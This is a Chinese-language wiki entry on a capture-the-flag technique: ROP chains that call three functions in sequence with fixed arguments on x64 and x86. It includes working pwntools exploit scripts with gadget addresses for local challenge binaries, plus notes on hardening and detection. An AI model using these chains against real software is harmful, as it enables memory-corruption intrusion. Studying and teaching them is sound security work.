---
id: binary-pwn-rop-x64-multicall-pop-rdi-pop-rsi-rdx-chain
title: ROP 多函数顺序调用链：pop rdi; ret 与 pop rsi; pop rdx 型 gadget 逐组设参依次调用三个函数，32 位用 pop esi; pop edi; pop ebp; ret 吃掉栈参数保持栈平衡
type: scenario
domain: binary
path: binary/pwn/rop
technique: rop-multicall-pop-rdi-pop-rsi-rdx-chain
tags:
- pwn
- rop
- x64
- x86
- stack-overflow
- multi-call
- pop-rdi
- stack-balance
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1382
  verified_at: '2026-12-18T22:44:50+08:00'
  notes: 已对照原文与图01核对：64位 pop rdi;ret + pop rsi;pop rdx 型 gadget 三段依次调 callme_one/two/three(1,2,3)，32位每段后用 pop esi;pop edi;pop ebp;ret 弹掉参数保持栈平衡，末段 0xdeadbeef；地址常量与原文 exp 一致；PoC 为等价整理，未复跑。
url: /docs/binary/pwn/rop/binary-pwn-rop-x64-multicall-pop-rdi-pop-rsi-rdx-chain/
draft: false
kb_aliases:
- ROP 多函数调用链
- pop rdi pop rsi pop rdx 设参
- 32 位 pop esi edi ebp 栈平衡
- ROP 顺序调用三个函数
- 多段 ROP 链拼接
---

## 一句话结论

当程序要求按顺序用固定参数调用多个函数（例如 `f1(1,2,3)`→`f2(1,2,3)`→`f3(1,2,3)` 才输出 flag）且存在栈溢出时，64 位把「`pop rdi; ret` + 参数 1 + `pop rsi; pop rdx` 型 gadget + 参数 2、3 + 函数地址」这一组按调用顺序重复拼三段即可；32 位参数本来就在栈上（返回地址后紧跟 1,2,3），每段后面接 `pop esi; pop edi; pop ebp; ret` 把上一函数消耗的三个栈参数弹掉，让 esp 回到下一段链的起点。

## 原理

- **ROP 调用函数的基本单元**：栈溢出覆盖返回地址后，链上每个「函数地址」由前一个 gadget 的 `ret` 弹出到 rip。64 位 System V 调用约定的前三个参数在 rdi、rsi、rdx，所以调用 3 参函数前要用 gadget 从栈上给这三个寄存器填值：`pop rdi; ret` 取第 1 个，`pop rsi; pop rdx; ret` 型 gadget 连续取第 2、3 个（若 gadget 带额外 pop 则补一个填充值）。
- **多函数顺序调用就是链的重复**：每段 `[pop_rdi][1][pop_rsi_rdx][2][3][fN]` 执行完 `fN` 后，`fN` 的 `ret` 会把下一段的 `pop rdi; ret` 弹成 rip，形成连续调用。只要把 `f1`、`f2`、`f3` 的地址（PLT/GOT 或库函数地址）依次排进去即可。
- **32 位 cdecl 差异**：参数不在寄存器而在栈上——进入函数时 `[esp]` 是返回地址，`[esp+4]`、`[esp+8]`、`[esp+12]` 是参数 1、2、3。所以不需要设参 gadget，只要在函数地址后紧跟 `p32(1)+p32(2)+p32(3)`。但这样函数的返回值地址被参数占了，函数 `ret` 会回到 `1` 上崩溃——所以给函数安排一个返回地址 `ret` 到 `pop esi; pop edi; pop ebp; ret`：它把三个参数弹进 esi/edi/ebp 消耗掉，最后一个 `ret` 正好把下一段链的函数地址弹进 eip。
- **栈平衡**：`pop esi/edi/ebp + ret` 共消耗 4 个栈槽（三个参数 + 一个返回地址的下一格），使 esp 对齐到下一段链；最后一段函数调用完不需要再回来，可把返回地址填成 `0xdeadbeef` 之类。
- **为什么可行**：所有地址都是固定（无 PIE）且可预测；gadget 来自程序自身的 `.text`/PLT，不依赖 badchar 或特殊条件。

## 触发条件

- 存在栈溢出且能覆盖返回地址；二进制无 PIE（或有信息泄露确定基址）。
- 程序/库中存在 `pop rdi; ret` 与 `pop rsi; …; pop rdx; …; ret` 型 gadget（64 位），或 32 位存在 `pop esi; pop edi; pop ebp; ret` 之类多弹栈 gadget。
- 需要调用的函数的地址已知（PLT 项、导出符号等），且调用顺序/参数固定可推导（可从提示或反编译得出）。
- 漏出函数在链接表里（PLT/GOT 有项），即使程序里有错误参数调用也无妨。

## 利用步骤

1. 用 IDA/Ghidra 看反编译：找溢出点（如 `fgets(buf, n, stdin)` 超过栈缓冲）、确认能覆盖到返回地址的偏移（64 位：buf 大小 + 8 字节 saved rbp；32 位：buf 大小 + 4 字节 saved ebp）。
2. 找 gadget：`ROPgadget --binary ./bin --only "pop|ret"`，定位 `pop rdi; ret` 和 `pop rsi; …pop rdx…; ret`（64 位）；32 位找 `pop esi; pop edi; pop ebp; ret`。
3. 确定要调用的 target 函数地址（PLT 或符号地址）。
4. 64 位按顺序拼链：每段 `pop_rdi_ret + p64(1) + pop_rsi_rdx_ret + p64(2) + p64(3) + p64(func)`。
5. 32 位按顺序拼链：每段 `p32(func) + p32(pop_esi_edi_ebp_ret) + p32(1) + p32(2) + p32(3)`，最后一段把 pop gadget 换成 `p32(0xdeadbeef)`。
6. 发送 payload，确认三个函数按序被调用并输出 flag。

## PoC

64 位（原文示例）：

```python
from pwn import *
p = process('./bin')
pop_rdi_ret = 0x401b23
pop_rsi_rdx_ret = 0x401ab1  # 原文标注的 pop rsi; pop rdx 型设参 gadget
callone, calltwo, callthree = 0x401850, 0x401870, 0x401810

payload  = b'a' * (0x20 + 0x08)
payload += p64(pop_rdi_ret) + p64(1) + p64(pop_rsi_rdx_ret) + p64(2) + p64(3) + p64(callone)
payload += p64(pop_rdi_ret) + p64(1) + p64(pop_rsi_rdx_ret) + p64(2) + p64(3) + p64(calltwo)
payload += p64(pop_rdi_ret) + p64(1) + p64(pop_rsi_rdx_ret) + p64(2) + p64(3) + p64(callthree)
p.sendline(payload)
p.interactive()
```

32 位（原文示例，栈平衡写法）：

```python
from pwn import *
p = process('./bin32')
pop_esi_edi_ebp_ret = 0x080488a9
callone, calltwo, callthree = 0x080485c0, 0x08048620, 0x080485b0

payload  = b'a' * (0x28 + 0x04)
payload += p32(callone) + p32(pop_esi_edi_ebp_ret) + p32(1) + p32(2) + p32(3)
payload += p32(calltwo) + p32(pop_esi_edi_ebp_ret) + p32(1) + p32(2) + p32(3)
payload += p32(callthree) + p32(0xdeadbeef) + p32(1) + p32(2) + p32(3)
p.sendline(payload)
p.interactive()
```

说明：32 位 `callone` 的返回地址即紧跟的 `pop_esi_edi_ebp_ret`（占掉 1 个栈槽），三个参数在它后面的 3 个槽；`pop esi; pop edi; pop ebp; ret` 逐个弹出 1、2、3 后 ret 到 `calltwo`。最后一次调用把返回地址写成 `0xdeadbeef` 即可。

## 变体与关联

- 变体：目标函数需要更多参数时，可用 `pop rdx; ret` + `pop rcx; ret` 等逐个填充；或使用 ret2csu（[[binary-pwn-rop-x64-csu-hidden-pop-rdi-rsi-gadgets]]）一次设定 rdx/rsi/edi。
- 变体：中间想回到主函数二次溢出时，可以把最后一段的返回地址换成 main 或 `_start` 地址。
- 关联：64 位单函数 `pop rdi; ret` 调 system 的基础链见 [[binary-pwn-rop-split-pop-rdi-ret-system-cat-flag]]；32 位栈参数布局与栈平衡见 [[binary-pwn-stack-32bit-gets-ret2win-backdoor]]。
- 边界：有 canary 需先泄露/绕过；PIE 需先泄基址；栈上有 NUL 限制时需确认 gadget 地址无 NUL。

## 检测与防御

- 防御：编译加 `-fstack-protector-all`、`-fPIE -pie`、`-Wl,-z,relro,-z,now`；开启 NX；减少不需要的 PLT 导出。
- 检测：二进制运行日志/核心转储中出现连续 pop rdi/pop rsi/pop rdx 型 gadget 的 ret 链；栈回溯显示返回地址指向 `.text` 中的 gadget 且栈上相邻为小整数参数。
- 响应：崩溃栈回溯中 gadget 特征可作为 ROP 利用信号（crash 报告里 rip 落在 pop/ret 地址、栈上有密集小整数）。
